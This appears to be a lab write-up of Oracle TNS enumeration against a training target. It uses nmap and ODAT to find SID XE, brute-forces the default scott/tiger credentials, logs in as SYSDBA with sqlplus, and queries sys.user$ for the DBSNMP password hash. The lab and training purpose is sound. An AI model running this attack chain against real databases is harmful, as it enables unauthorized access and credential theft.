In this lab, I performed Oracle TNS service enumeration to identify valid database SIDs, discover valid credentials, and retrieve the password hash of the `DBSNMP` user.

I started by scanning the target with Nmap, which revealed an `Oracle TNS listener 11.2.0.2.0` running on TCP port `1521`.

```bash
sudo nmap -p1521 -sV 10.129.205.19 --open
```

With the listener confirmed, I installed the ODAT (Oracle Database Attacking Tool) and all of its dependencies. Recent versions of ODAT rely on the modern `oracledb` (python-oracledb) driver instead of the legacy `cx_Oracle` shown in older guides, so both the Python libraries and the Oracle Instant Client are required.

```bash
sudo apt-get update
sudo apt-get install -y build-essential python3-dev libaio1 python3-scapy libgmp-dev
sudo pip3 install oracledb colorlog termcolor passlib python-libnmap pycryptodome openpyxl
cd ~
git clone https://github.com/quentinhardy/odat.git
cd odat/
git submodule init
git submodule update
```

I verified the installation with `./odat.py -h`, which printed the *Oracle Database Attacking Tool* banner. I also installed the Oracle Instant Client and SQL*Plus, and registered the client libraries with the system loader:

```bash
sudo apt install -y oracle-instantclient-basic oracle-instantclient-sqlplus libaio1
sudo sh -c "echo /usr/lib/oracle/12.2/client64/lib > /etc/ld.so.conf.d/oracle-instantclient.conf"
sudo ldconfig
```

I then ran a full enumeration scan using `./odat.py all -s 10.129.205.19`, answering `c` at the interactive prompts to continue without asking. The scan discovered the valid SID `XE` along with the service names `PLSExtProc` and `XEXDB`.

```bash
cd ~/odat
./odat.py all -s 10.129.205.19
```

During the scan, ODAT reported the error `DPI-1047: Cannot locate a 64-bit Oracle Client library (libclntsh.so)`. This caused the credential brute-force module to silently fail with `No found a valid account`, because the driver fell back to thin mode, which cannot authenticate against this Oracle 11g target. I fixed it by exporting the client library path and re-running the brute-force module directly against the `XE` SID:

```bash
export LD_LIBRARY_PATH=/usr/lib/oracle/12.2/client64/lib:$LD_LIBRARY_PATH
./odat.py passwordguesser -s 10.129.205.19 -d XE --accounts-file accounts/accounts_multiple.txt
```

This time the module discovered the valid credentials `scott/tiger`:

```
[+] Valid credentials found: scott/tiger. Continue...
```

Next, I connected to the database as `SYSDBA` using SQL*Plus. The login returned the harmless warning `ORA-28002: the password will expire within 7 days`, and I received a session with elevated privileges:

```bash
sqlplus scott/tiger@10.129.205.19/XE as sysdba
```

After successfully authenticating, I executed the following SQL query to extract the password hashes from the `sys.user$` table:

```sql
SELECT name, password FROM sys.user$ WHERE name = 'DBSNMP';
```

The query returned the 16-character hexadecimal password hash for the `DBSNMP` account, completing the final objective of the lab.

This exercise strengthened my understanding of Oracle TNS enumeration, SID discovery with ODAT, Oracle Instant Client troubleshooting (thin vs. thick driver mode), credential brute-forcing, and privileged hash extraction using the `sys.user$` table via `SYSDBA`.


<img width="1208" height="340" alt="image" src="https://github.com/user-attachments/assets/160b4279-ca2c-45b2-8902-8041c9c9f19b" />
<img width="953" height="505" alt="image" src="https://github.com/user-attachments/assets/565ab73b-de85-4d8e-8a19-a9af1c54a9ad" />





